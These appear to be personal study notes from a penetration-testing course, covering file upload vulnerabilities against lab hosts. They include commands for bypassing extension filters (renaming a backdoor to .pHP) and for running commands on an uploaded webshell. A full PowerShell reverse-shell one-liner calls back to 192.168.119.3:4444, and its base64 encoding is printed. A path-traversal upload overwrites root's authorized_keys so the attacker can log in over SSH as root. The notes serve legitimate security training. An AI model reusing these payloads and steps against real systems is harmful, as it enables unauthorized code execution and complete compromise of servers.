
**Upload same File twice to check what happens
```
.asp
.aspx
.asmx
.ashx
.axd
.cshtml
.config
.vb
.html
.htm
.php
.php3
.php4
.php5
.phtml
.cgi
.jsp
.jspa
.jspf
.jsw
.jtml
.cfm
.shtm
.shtml
.pl
.py
.rb
.txt
.log
.ini
.dat
.bak
.zip
.tar
.gz
.rar
.7z
.doc
.docx
.xls
.xlsx
.pdf
.png
.jpg
.jpeg
.gif
.bmp
.svg
.mp4
.mp3
.exe
.dll
.bat
.sh
.ps1
.vbs
.hta
.wsf
.wsc
.jar
.class
.xap
.swf
.db
.db3
.sql
.sqlite
.dbf
.ndf
.mdf
.ldf

```

## 9.3 File Upload Vulnerabilities

### 🎯 Objectives

- Understand different types of File Upload vulnerabilities
    
- Identify upload vectors in web applications
    
- Exploit these vulnerabilities to gain code execution
    

### 📂 Categories of File Upload Vulnerabilities

1. **Executable Uploads**
    
    - Uploading scripts (e.g., `.php`, `.jsp`, `.asp`) and executing them via direct access.
        
2. **Upload + Other Vulnerability**
    
    - Uploading harmless-looking files combined with:
        
        - Directory Traversal
            
        - XXE or XSS (e.g., SVG containing payloads)
            
3. **User Interaction Required**
    
    - Malicious document with macros (e.g., `.docx`) opened by a victim.
        

> ✅ Focus in this unit: Categories 1 and 2

---

## 9.3.1 Using Executable Files

### 🔍 Identifying Upload Points

- Common upload features:
    
    - CMS profile avatars
        
    - Contact/Career forms
        
    - Blog file attachments
        
- Use enumeration to spot hidden or misnamed upload functions
    

### 🧪 Testing Upload Restrictions

```bash
# Step 1: Upload harmless file
echo "this is a test" > test.txt
```

✅ Success = Upload system not strictly checking file types

---

### 🚫 Bypassing File Type Filters

- Filters may block `.php` or `.phtml` extensions
    
- **Bypass methods**:
    
    - Use lesser-known extensions: `.php7`, `.phps`, `.pHp`
        
    - Capitalize characters to evade basic string comparison
        

```bash
# Rename to bypass filter
mv simple-backdoor.php simple-backdoor.pHP
```

✅ Successfully bypassed filter and uploaded the file

---

### 💻 Command Execution via Webshell

- Access uploaded shell and send command:
    

```bash
curl http://192.168.50.189/meteor/uploads/simple-backdoor.pHP?cmd=dir
```

📂 Output shows directory contents ➔ RCE achieved

---

### 📡 Getting a Reverse Shell

#### 🛠️ Step 1: Start Netcat Listener

```bash
nc -nvlp 4444
```

#### 🛠️ Step 2: Encode PowerShell Reverse Shell in Base64

```powershell
$Text = '<powershell_reverse_shell_code>'
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)
$EncodedText = [Convert]::ToBase64String($Bytes)
```

#### 🛠️ Step 3: Trigger Webshell

```bash
curl "http://192.168.50.189/meteor/uploads/simple-backdoor.pHP?cmd=powershell%20-enc%20<encoded_text>"
```

✅ Netcat receives shell

```bash
whoami
nt authority\system
```

---

### 🐚 Webshell Types in Kali

```bash
ls -la /usr/share/webshells
```

- PHP
    
- ASP
    
- ASPX
    
- JSP
    
- Perl
    
- CFM
    

> ⚠️ Each shell depends on the server-side language used by the target

---

### 🔁 Alternative Upload Vectors

- Rename `.txt` file to `.php` after upload (if app allows renaming)
    
- Use double extensions (`image.jpg.php`)
    
- Abuse MIME type mismatches (content-type header tricks)
    

---

### ✅ Summary

- File upload vulnerabilities can grant full RCE when combined with weak filtering
    
- Enumeration and filter evasion are key
    
- After upload, trigger command via browser/curl
    
- Webshell + Netcat = system access
## PWSH powershell one liner
```
kali@kali:~$ pwsh
PowerShell 7.1.3
Copyright (c) Microsoft Corporation.

https://aka.ms/powershell
Type 'help' to get help.

PS> $Text = '$client = New-Object System.Net.Sockets.TCPClient("192.168.119.3",4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'


PS> $Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)

PS> $EncodedText =[Convert]::ToBase64String($Bytes)

PS> $EncodedText
JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0
...
AYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA


PS> exit
```

## 9.3.2 Using Non-Executable Files

### 📦 File Uploads Without Code Execution

- File uploads can still be dangerous **even without direct execution**.
    
- Sometimes upload mechanisms allow unrestricted file types but **do not allow execution** (e.g., Google Drive).
    
- We need to combine **file upload with another vulnerability**, such as **Directory Traversal**, to achieve impact.
    

---

### 🔍 Application Recon

- Navigate to `http://mountaindesserts.com:8000`
    
- New version of the app runs on **Linux** and still allows file uploads.
    
- PHP files like `index.php` and `admin.php` no longer exist:
    

```
curl http://mountaindesserts.com:8000/index.php
curl http://mountaindesserts.com:8000/meteor/index.php
curl http://mountaindesserts.com:8000/admin.php
```

---

### 🔐 Uploading Test File

- Upload `test.txt` using the web form (confirmed upload success).
    
- Use Burp to intercept and replay the POST request.
    

---

### 🚧 Directory Traversal with File Upload

- Modify the filename in the upload request:
    

```
filename="../../../../../../../test.txt"
```

- Observe if the path is accepted or echoed in the response.
    
- Assume file placement succeeded and attempt to **blindly overwrite sensitive files**.
    

> ⚠️ In real-life tests, blindly overwriting files can cause data loss or outages.

---

### 🧑‍💻 Web Server Permissions

- Linux web servers often run as `www-data`
    
- Windows IIS uses `Network Service` or **Application Pool Identities**
    
- Sometimes applications are misconfigured to run as **root or Administrator**
    

---

### 🔐 Attempt: Overwrite Root SSH Key

#### 🛠️ Prepare SSH Keys

```
ssh-keygen -f fileup
cat fileup.pub > authorized_keys
```

#### 🗂️ Upload via Traversal

- Use Burp to intercept upload.
    
- Change filename to:
    

```
../../../../../../../root/.ssh/authorized_keys
```

---

### 🔑 SSH Access via Uploaded Key

**Create SSH-Keypair
```
kali@kali:~$ ssh-keygen
Generating public/private rsa key pair.
Enter file in which to save the key (/home/kali/.ssh/id_rsa): fileup
Enter passphrase (empty for no passphrase): 
Enter same passphrase again: 
Your identification has been saved in fileup
Your public key has been saved in fileup.pub
...

kali@kali:~$ cat fileup.pub > authorized_keys
```

![[Pasted image 20250525103556.png]]
#### 🧹 Remove old host keys

```
rm ~/.ssh/known_hosts
```

#### 🔌 Connect to SSH on port 2222

```
ssh -p 2222 -i fileup root@mountaindesserts.com
```

#### ✅ Result

```
root@76b77a6eae51:~#
```

---

### 🧠 Summary

- File upload + directory traversal can lead to **critical impact**, even without code execution.
    
- Always test if file placement can go outside web root.
    
- Try overwriting sensitive files (e.g., `authorized_keys`, `.bashrc`, config files).
    
- Consider server-side misconfigurations where the app runs as a high-privilege user.
